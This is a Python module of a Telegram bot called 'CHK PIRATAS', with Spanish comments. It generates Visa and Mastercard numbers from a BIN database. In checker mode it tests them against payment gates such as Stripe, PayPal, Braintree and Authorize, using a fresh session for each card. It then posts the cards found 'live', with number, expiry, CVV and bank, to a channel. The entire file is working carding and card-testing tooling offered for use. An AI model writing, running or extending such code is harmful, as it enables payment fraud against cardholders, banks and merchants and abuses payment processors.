"""
Motor del Scrapper — CHK PIRATAS
Genera tarjetas Visa/Mastercard y las publica en el canal.

Modos:
  - /scrapper start       → envía tarjetas generadas sin chequear (modo intervalo)
  - /scrapperst           → chequea con Stripe ST antes de enviar, solo live
  - /scrapperstr          → chequea con Stripe6 (str) antes de enviar, solo live
  - /scrapperse           → chequea con StripeSE (se) antes de enviar, solo live
  - /scrapperpp           → chequea con PayPal (pp)
  - /scrapperbt           → chequea con Braintree (bt)
  - /scrapperaz           → chequea con Authorize (az)
  - /scrapperbs           → chequea con Braintree (bt) [alias]
  ... y así para cada gate por su command

En modo checker no hay intervalo fijo: genera, chequea, y si es live envía.
Si no es live, genera la siguiente. Las estadísticas muestran cuántas
se chequearon vs cuántas resultaron live.
"""
import asyncio
import random
from collections import deque
from datetime import datetime
from typing import Optional

from aiogram import Bot
from aiogram.types import BufferedInputFile

from app.core.logging import get_logger
from app.modules.bin_lookup.csv_loader import _BIN_DB
from app.utils.generator import Generator
from app.scrapper.card_image import generate_card_image

logger = get_logger("scrapper.engine")

# ── Estado global ─────────────────────────────────────────────────────────────
_running:        bool                    = False
_interval:       int                     = 30
_banned_bins:    set                     = set()
_task:           Optional[asyncio.Task]  = None
_cards_sent:     int                     = 0
_cards_checked:  int                     = 0   # solo en modo checker
_errors:         int                     = 0
_started_at:     Optional[datetime]      = None
_mode:           str                     = "free"   # "free" | gate command (st, str, se...)
_recent_bins:    deque                   = deque(maxlen=50)
_fixed_bin_str:  Optional[str]           = None    # e.g. "453671|02|2029" — None = aleatorio

ALLOWED_BRANDS = {"VISA", "MASTERCARD"}


# ── Helpers ───────────────────────────────────────────────────────────────────
def is_running() -> bool:  return _running
def get_interval() -> int: return _interval
def get_mode() -> str:     return _mode

def get_stats() -> dict:
    uptime = "—"
    if _started_at:
        delta = datetime.utcnow() - _started_at
        h, rem = divmod(int(delta.total_seconds()), 3600)
        m, s   = divmod(rem, 60)
        uptime = f"{h:02d}:{m:02d}:{s:02d}"
    return {
        "running":        _running,
        "mode":           _mode,
        "interval":       _interval,
        "cards_sent":     _cards_sent,
        "cards_checked":  _cards_checked,
        "errors":         _errors,
        "banned_bins":    len(_banned_bins),
        "total_bins":     len(_BIN_DB),
        "uptime":         uptime,
        "fixed_bin_str":  _fixed_bin_str,
    }

def ban_bin(bin6: str) -> bool:
    bin6 = bin6.strip()[:6]
    if not bin6.isdigit() or len(bin6) != 6:
        return False
    _banned_bins.add(bin6)
    return True

def unban_bin(bin6: str) -> bool:
    bin6 = bin6.strip()[:6]
    if bin6 in _banned_bins:
        _banned_bins.discard(bin6)
        return True
    return False

def set_interval(seconds: int) -> bool:
    global _interval
    if seconds < 5:
        return False
    _interval = seconds
    return True


# ── BIN picker ────────────────────────────────────────────────────────────────
def _pick_random_bin() -> Optional[tuple]:
    if not _BIN_DB:
        return None

    def allowed(k: str, v: dict) -> bool:
        brand = v.get("brand", "").upper()
        # Solo VISA (primer dígito 4) o MASTERCARD (primer dígito 5)
        if brand == "VISA"       and k.startswith("4"): return True
        if brand == "MASTERCARD" and k.startswith("5"): return True
        return False

    available = [
        (k, v) for k, v in _BIN_DB.items()
        if k not in _banned_bins and k not in _recent_bins and allowed(k, v)
    ]
    if len(available) < 10:
        available = [
            (k, v) for k, v in _BIN_DB.items()
            if k not in _banned_bins and allowed(k, v)
        ]
    if not available:
        return None

    chosen = random.choice(available)
    _recent_bins.append(chosen[0])
    return chosen


# ── BIN fijo ──────────────────────────────────────────────────────────────────
def _pick_fixed_bin() -> Optional[tuple]:
    """
    Devuelve el BIN fijado por el usuario (e.g. '453671|02|2029').
    Busca info en _BIN_DB por los primeros 6 dígitos; si no está, devuelve
    un dict genérico basado en el prefijo.
    """
    if not _fixed_bin_str:
        return None
    full_bin = _fixed_bin_str.split("|")[0]
    bin6 = full_bin[:6]
    info = _BIN_DB.get(bin6, {})
    if not info:
        # Construir info mínima desde el dígito inicial
        brand = "VISA" if bin6.startswith("4") else "MASTERCARD" if bin6.startswith("5") else "UNKNOWN"
        info = {
            "bank":         "UNKNOWN BANK",
            "brand":        brand,
            "type":         "",
            "level":        "",
            "country_flag": "🏴‍☠️",
            "country_name": "??",
        }
    return full_bin, info


def _build_caption(
    number, month, year, cvv,
    bank, country_flag, country_name,
    brand, card_type, level,
    suggested, timestamp,
    gate_name=None,
) -> str:
    exp = f"{month.zfill(2)}/{year[-2:]}"

    sug_lines = ""
    for i, s in enumerate(suggested[:3], 1):
        parts = s.split("|")
        if len(parts) >= 4:
            sug_lines += f"│ {i}. <code>{parts[0]}|{parts[1]}|{parts[2]}|{parts[3]}</code>\n"

    tipo = ""
    if brand and brand not in ("N/A", ""):
        tipo = brand
        if card_type and card_type not in ("N/A", ""):
            tipo += f" {card_type}"
        if level and level not in ("N/A", ""):
            tipo += f" — {level}"

    header = (
        f"💳 <b>SCRAPPER PIRATA</b>"
        + (f" — <b>{gate_name} ✅ LIVE</b>" if gate_name else " ⭐️")
        + "\n"
    )

    caption = (
        f"{header}"
        f"━━━━━━━━━━━━━━━━━━━━━━\n"
        f"🎯 TARJETA ✅ <b>{'LIVE' if gate_name else 'GENERADA'}</b>\n"
        f"📟 <b>Número:</b>  <code>{number}</code>\n"
        f"📅 <b>Expira:</b>  <code>{exp}</code>\n"
        f"🔐 <b>CVV:</b>     <code>{cvv}</code>\n"
        f"🏦 <b>Banco:</b>   {bank}\n"
        f"🌍 <b>País:</b>    {country_flag} {country_name}\n"
    )
    if tipo:
        caption += f"💎 <b>Tipo:</b>    {tipo}\n"

    caption += f"━━━━━━━━━━━━━━━━━━━━━━\n"

    if gate_name:
        caption += f"⚡️ Chequeada con <b>{gate_name}</b>  |  🕒 {timestamp}\n"
    else:
        caption += f"⚡️ Generación en Tiempo Real  |  🕒 {timestamp}\n"

    caption += f"━━━━━━━━━━━━━━━━━━━━━━\n"

    if sug_lines:
        caption += f"💡 <b>SUGERIDAS DEL MISMO BIN</b>\n{sug_lines}"

    return caption.strip()


# ── Envío ─────────────────────────────────────────────────────────────────────
async def _send_card(bot: Bot, channel_id, number, month, year, cvv,
                     bank, country_flag, country_name, brand, card_type,
                     level, suggested, gate_name=None):
    global _cards_sent
    now_str = datetime.utcnow().strftime("%H:%M:%S")
    caption = _build_caption(
        number=number, month=month, year=year, cvv=cvv,
        bank=bank, country_flag=country_flag, country_name=country_name,
        brand=brand, card_type=card_type, level=level,
        suggested=suggested, timestamp=now_str,
        gate_name=gate_name,
    )

    # Imagen limpia sin datos encima
    img_bytes = generate_card_image()

    if img_bytes:
        await bot.send_photo(
            chat_id=channel_id,
            photo=BufferedInputFile(img_bytes, filename="card.png"),
            caption=caption,
            parse_mode="HTML",
        )
    else:
        await bot.send_message(
            chat_id=channel_id,
            text=caption,
            parse_mode="HTML",
        )

    _cards_sent += 1
    logger.info(f"[#{_cards_sent}] Enviada | {number} | {bank} | gate={gate_name or 'free'}")


# ── Loop modo FREE (sin chequeo, por intervalo) ───────────────────────────────
async def _loop_free(bot: Bot, channel_id) -> None:
    global _running, _errors

    while _running:
        try:
            if _fixed_bin_str:
                result = _pick_fixed_bin()
                bin_str_for_gen = _fixed_bin_str  # usa mes/año fijo también
            else:
                result = _pick_random_bin()
                bin_str_for_gen = None

            if not result:
                logger.warning("Sin BINs disponibles, esperando 15s...")
                await asyncio.sleep(15)
                continue

            full_bin, info = result
            bank         = info.get("bank",         "UNKNOWN BANK")
            brand        = info.get("brand",        "VISA")
            card_type    = info.get("type",         "")
            level        = info.get("level",        "")
            country_flag = info.get("country_flag", "🏴‍☠️")
            country_name = info.get("country_name", "??")

            gen_input = bin_str_for_gen if bin_str_for_gen else full_bin
            gen   = Generator(gen_input, quantity=4, return_list=True)
            cards = gen.generate_ccs()
            if not cards:
                continue

            parts = cards[0].split("|")
            if len(parts) < 4:
                continue

            number, month, year, cvv = parts[0], parts[1], parts[2], parts[3]

            await _send_card(
                bot, channel_id,
                number, month, year, cvv,
                bank, country_flag, country_name,
                brand, card_type, level,
                suggested=cards[1:],
                gate_name=None,
            )

        except asyncio.CancelledError:
            break
        except Exception as e:
            _errors += 1
            logger.error(f"Error loop free ({_errors}): {e}")
            await asyncio.sleep(5)
            continue

        try:
            await asyncio.sleep(_interval)
        except asyncio.CancelledError:
            break


# ── Loop modo CHECKER (chequea con gate, solo envía live) ─────────────────────

def _invalidate_gate_session(gate_cmd: str) -> None:
    """
    Fuerza sesión nueva para el siguiente chequeo.
    Cada tarjeta debe chequearse con su propia sesión limpia.
    """
    try:
        if gate_cmd in ("st", "str", "se"):
            from app.modules.gates.stripe_gates.stripe_session import invalidate_session
            invalidate_session()
        # Los demás gates crean requests.Session internamente en cada check()
        # a través de BaseGate._make_session(), no cachean — no necesitan invalidación.
    except Exception:
        pass


async def _loop_checker(bot: Bot, channel_id, gate_cmd: str) -> None:
    global _running, _errors, _cards_checked

    # Importar gate
    from app.services.gate_registry import create_registry
    registry = create_registry()
    gate = registry.get(gate_cmd)
    if not gate:
        logger.error(f"Gate '{gate_cmd}' no encontrado en el registro")
        _running = False
        return

    gate_name = gate.name
    logger.info(f"Scrapper checker iniciado con gate: {gate_name} ({gate_cmd})")

    while _running:
        try:
            if _fixed_bin_str:
                result = _pick_fixed_bin()
                bin_str_for_gen = _fixed_bin_str
            else:
                result = _pick_random_bin()
                bin_str_for_gen = None

            if not result:
                logger.warning("Sin BINs disponibles, esperando 15s...")
                await asyncio.sleep(15)
                continue

            full_bin, info = result
            bank         = info.get("bank",         "UNKNOWN BANK")
            brand        = info.get("brand",        "VISA")
            card_type    = info.get("type",         "")
            level        = info.get("level",        "")
            country_flag = info.get("country_flag", "🏴‍☠️")
            country_name = info.get("country_name", "??")

            # Generar 3 tarjetas del mismo BIN para chequear
            gen_input = bin_str_for_gen if bin_str_for_gen else full_bin
            gen   = Generator(gen_input, quantity=3, return_list=True)
            cards = gen.generate_ccs()
            if not cards:
                continue

            # Chequear cada tarjeta — si alguna es live, enviar y pasar al siguiente BIN
            for card_str in cards:
                if not _running:
                    break

                parts = card_str.split("|")
                if len(parts) < 4:
                    continue

                number, month, year, cvv = parts[0], parts[1], parts[2], parts[3]
                _cards_checked += 1

                # Sesión nueva para cada tarjeta
                _invalidate_gate_session(gate_cmd)

                try:
                    check = await gate.check(number, month, year, cvv)
                except Exception as e:
                    _errors += 1
                    logger.warning(f"Error chequeando {number[:6]}...: {e}")
                    await asyncio.sleep(10)
                    continue

                logger.info(
                    f"[chk #{_cards_checked}] {number[:6]}... "
                    f"→ {check.status} | {check.message[:50]}"
                )

                if check.is_live:
                    await _send_card(
                        bot, channel_id,
                        number, month, year, cvv,
                        bank, country_flag, country_name,
                        brand, card_type, level,
                        suggested=[],   # no sugeridas en modo checker
                        gate_name=gate_name,
                    )
                    break  # BIN confirmado live — pasar al siguiente BIN

                # 10 segundos entre cada chequeo para no saturar el gate
                await asyncio.sleep(10)

        except asyncio.CancelledError:
            break
        except Exception as e:
            _errors += 1
            logger.error(f"Error loop checker ({_errors}): {e}")
            await asyncio.sleep(5)
            continue


# ── Controles públicos ────────────────────────────────────────────────────────
async def start_scrapper(bot: Bot, channel_id, gate_cmd: str = "free", fixed_bin_str: Optional[str] = None) -> bool:
    global _task, _running, _started_at, _cards_sent, _cards_checked, _errors, _mode, _fixed_bin_str
    if _running:
        return False
    _running        = True
    _started_at     = datetime.utcnow()
    _cards_sent     = 0
    _cards_checked  = 0
    _errors         = 0
    _mode           = gate_cmd
    _fixed_bin_str  = fixed_bin_str  # None = aleatorio, "453671|02|2029" = fijo

    if gate_cmd == "free":
        _task = asyncio.create_task(_loop_free(bot, channel_id))
    else:
        _task = asyncio.create_task(_loop_checker(bot, channel_id, gate_cmd))

    return True


async def stop_scrapper() -> bool:
    global _task, _running
    if not _running:
        return False
    _running = False
    if _task:
        _task.cancel()
        try:
            await _task
        except asyncio.CancelledError:
            pass
        _task = None
    return True